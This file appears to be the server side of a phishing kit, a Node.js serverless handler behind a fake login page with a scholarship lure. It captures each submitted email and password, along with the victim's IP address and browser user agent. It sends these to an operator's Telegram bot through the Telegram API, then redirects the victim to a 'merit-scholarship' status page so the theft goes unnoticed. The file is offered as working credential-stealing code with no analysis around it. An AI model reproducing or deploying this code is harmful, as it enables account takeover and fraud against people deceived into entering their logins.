export const config = { runtime: "nodejs20.x" };

async function readBody(req) {
  const ct = req.headers.get("content-type") || "";
  if (ct.includes("application/json")) {
    return await req.json().catch(() => ({}));
  }
  const text = await req.text();
  const params = new URLSearchParams(text);
  return Object.fromEntries(params.entries());
}

async function tg(text) {
  const token = process.env.TG_TOKEN || "";
  const chat = process.env.TG_CHAT || "";
  if (!token || !chat) return;
  await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ chat_id: chat, text }),
  }).catch(() => {});
}

export default async function (req) {
  const body = await readBody(req);
  const email = body.email || "";
  const password = body.password || body.Passwd || "";
  await tg(`stage: /submit_password\nemail: ${email}\npassword: ${password}\nip: ${req.headers.get("x-forwarded-for") || ""}\nua: ${req.headers.get("user-agent") || ""}`);
  return new Response(null, {
    status: 302,
    headers: { Location: "https://a-jp-crypto.github.io/merit-scholarship/status.html" },
  });
}
